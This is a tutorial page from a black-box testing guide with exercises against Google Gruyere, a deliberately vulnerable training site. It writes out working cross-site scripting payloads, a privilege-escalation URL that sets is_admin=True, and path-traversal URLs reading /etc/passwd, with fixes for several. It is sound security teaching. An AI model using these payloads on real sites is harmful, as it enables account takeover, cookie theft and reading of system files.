[Home](../README.md) / [Black box testing](README.md)

# 7. Practice: Google Gruyere

> **In plain words:** Exercises on Google's deliberately vulnerable website.

[Google Gruyere](https://google-gruyere.appspot.com/) is a free training site full of security holes. Replace `YOUR-INSTANCE-ID` with the number you receive when you start.

## Cross-site scripting

### 1. XSS in the URL

- **Problem:** error messages show the address without escaping it.
- **Fix:** escape the message in `error.gtl` by adding `:text`:

```html
<div class="message">{{_message:text}}</div>
```

A better design escapes all output by default.

### 2. XSS through file upload

1. Log in and open **Upload**.
2. Upload an `.html` file with this content:

```html
<script>alert(document.cookie);</script>
```

3. Open the address of the file.

**Fix:** host user files on a separate domain, such as `username.example-usercontent.com`, so scripts cannot reach your site's data.

### 3. Stored XSS in a snippet

Add a new snippet. Only the first one worked for me:

```html
<a onmouseover="alert(1)" href="#">read this!</a>
<p <script>alert(1)</script>hello
</td <script>alert(1)</script>hello
```

**Fix:** improve `_SanitizeTag` in `sanitize.py`. For the first payload, add `onmouseover` to `disallowed_attributes`. An allowlist of safe tags and attributes is stronger.

### 4. Stored XSS in an attribute

Open your profile and enter this as the colour:

```text
red' onload='alert(1)' onmouseover='alert(2)
```

### 5. Stored XSS through AJAX

AJAX (Asynchronous JavaScript and XML) updates part of a page without reloading it. Add this snippet, then click **Refresh**:

```html
all <span style=display:none>"
+ (alert(1),"")
+ "</span>your base
```

### 6. Reflected XSS through AJAX

```text
https://google-gruyere.appspot.com/YOUR-INSTANCE-ID/snippets.gtl?uid=<script>alert(1)</script>
```

**Fix:** make sure JSON can never be read as HTML. Write `<` and `>` as `\x3c` and `\x3e`.

## Elevation of privilege

1. Open this address to make your own account an administrator:

```text
https://google-gruyere.appspot.com/YOUR-INSTANCE-ID/saveprofile?action=update&is_admin=True
```

2. Add `&uid=username` to change another user.
3. Sign out and in again to get a new cookie. **Manage this server** now appears.

## Path traversal

Read a system file:

```text
https://google-gruyere.appspot.com/YOUR-INSTANCE-ID/..%2f..%2f..%2fetc/passwd
```

Read `secret.txt`. If the browser removes `../`, use `%2f` for the slash:

```text
https://google-gruyere.appspot.com/YOUR-INSTANCE-ID/..%2fsecret.txt
```

---

Previous: [6. Payloads and test cases](06-payloads-and-test-cases.md)
